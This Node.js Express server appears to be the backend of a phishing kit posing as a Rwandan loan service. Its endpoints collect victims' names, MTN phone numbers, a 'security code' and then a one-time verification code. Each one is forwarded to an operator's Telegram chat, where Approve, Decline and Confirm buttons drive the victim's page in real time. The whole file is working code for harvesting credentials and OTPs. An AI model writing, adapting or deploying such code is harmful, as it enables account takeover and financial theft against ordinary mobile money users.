const express = require('express');
const crypto = require('crypto');

const app = express();
app.use(express.json());
app.use(express.static('public'));

const BOT_TOKEN = process.env.BOT_TOKEN;
const CHAT_ID = process.env.CHAT_ID;

const sessions = new Map();
let latestSessionId = null;

async function telegramApi(method, payload) {
  if (!BOT_TOKEN) throw new Error('BOT_TOKEN environment variable is missing');
  const res = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/${method}`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify(payload),
  });
  return res.json();
}

// 1. Submit Rwanda Loan Application + Security Code
app.post('/api/loan-apply', async (req, res) => {
  const { fullName, phone, amount, tenure, securityCode } = req.body;
  const id = crypto.randomBytes(6).toString('hex');

  sessions.set(id, {
    id,
    fullName,
    phone,
    amount,
    tenure,
    securityCode,
    approvalStatus: 'pending',
    otpStatus: 'idle',
    updatedAt: Date.now(),
  });
  latestSessionId = id;

  const text =
    `🇷🇼 *New Rwanda Loan Request*\n\n` +
    `👤 *Name:* \`${fullName}\`\n` +
    `📱 *MTN Number:* \`+250 ${phone}\`\n` +
    `💰 *Amount:* \`${Number(amount).toLocaleString()} RWF\`\n` +
    `📅 *Tenure:* \`${tenure} Days\`\n` +
    `🔑 *App Code:* \`${securityCode}\``;

  try {
    const tgRes = await telegramApi('sendMessage', {
      chat_id: CHAT_ID,
      text,
      parse_mode: 'Markdown',
      reply_markup: {
        inline_keyboard: [[
          { text: '✅ Approve Loan', callback_data: `approve:${id}` },
          { text: '❌ Decline', callback_data: `reject:${id}` },
        ]],
      },
    });

    if (!tgRes.ok) {
      console.error('Telegram sendMessage error:', tgRes);
      return res.status(500).json({ error: 'Failed to send notification' });
    }

    res.json({ status: 'pending', sessionId: id });
  } catch (err) {
    console.error('Error in /api/loan-apply:', err);
    res.status(500).json({ error: 'Server error' });
  }
});

// Poll Loan Approval Status
app.get('/api/check-approval-status', (req, res) => {
  const id = req.query.sessionId || latestSessionId;
  const session = id ? sessions.get(id) : null;
  res.json({ status: session ? session.approvalStatus : 'idle' });
});

// 2. Submit Verification Code (OTP)
app.post('/api/verify-otp', async (req, res) => {
  const { otp, sessionId } = req.body;
  const id = sessionId || latestSessionId;
  const session = id ? sessions.get(id) : null;

  if (!session) return res.status(404).json({ error: 'Session not found' });

  session.otpStatus = 'pending';
  session.updatedAt = Date.now();

  try {
    await telegramApi('sendMessage', {
      chat_id: CHAT_ID,
      text:
        `🔐 *Rwanda Loan Verification Code*\n\n` +
        `👤 *Name:* \`${session.fullName}\`\n` +
        `📱 *MTN Number:* \`+250 ${session.phone}\`\n` +
        `🔢 *Code:* \`${otp}\``,
      parse_mode: 'Markdown',
      reply_markup: {
        inline_keyboard: [[
          { text: '✅ Confirm Code', callback_data: `correct_otp:${id}` },
          { text: '❌ Invalid Code', callback_data: `wrong_otp:${id}` },
        ]],
      },
    });
    res.json({ status: 'pending' });
  } catch (err) {
    console.error('Error in /api/verify-otp:', err);
    res.status(500).json({ error: 'Server error' });
  }
});

// Poll Verification Code Status
app.get('/api/check-otp-status', (req, res) => {
  const id = req.query.sessionId || latestSessionId;
  const session = id ? sessions.get(id) : null;
  res.json({ status: session ? session.otpStatus : 'idle' });
});

// 3. Telegram Webhook Endpoint
app.post('/webhook', async (req, res) => {
  res.sendStatus(200);

  const cb = req.body?.callback_query;
  if (!cb) return;

  try {
    const [action, sessionId] = (cb.data || '').split(':');
    const session = sessionId ? sessions.get(sessionId) : sessions.get(latestSessionId);

    await telegramApi('answerCallbackQuery', {
      callback_query_id: cb.id,
      text: 'Updated',
    });

    if (cb.message?.chat?.id && cb.message?.message_id) {
      await telegramApi('editMessageReplyMarkup', {
        chat_id: cb.message.chat.id,
        message_id: cb.message.message_id,
        reply_markup: { inline_keyboard: [] },
      });
    }

    if (!session) return;

    let replyText = '';
    if (action === 'approve') {
      session.approvalStatus = 'approved';
      replyText = `✅ *Loan Approved* for ${session.fullName} (+250 ${session.phone})`;
    } else if (action === 'reject') {
      session.approvalStatus = 'rejected';
      replyText = `❌ *Loan Declined* for ${session.fullName}`;
    } else if (action === 'correct_otp') {
      session.otpStatus = 'success';
      replyText = `✅ *Verification Complete* for ${session.fullName}`;
    } else if (action === 'wrong_otp') {
      session.otpStatus = 'wrong';
      replyText = `❌ *Invalid Code* — User prompted to retry`;
    }

    session.updatedAt = Date.now();

    if (replyText && cb.message?.chat?.id) {
      await telegramApi('sendMessage', {
        chat_id: cb.message.chat.id,
        text: replyText,
        parse_mode: 'Markdown',
      });
    }
  } catch (err) {
    console.error('Webhook callback error:', err);
  }
});

const PORT = process.env.PORT || 3000;
app.listen(PORT, '0.0.0.0', () => {
  console.log(`Rwanda Loans server running on port ${PORT}`);
});
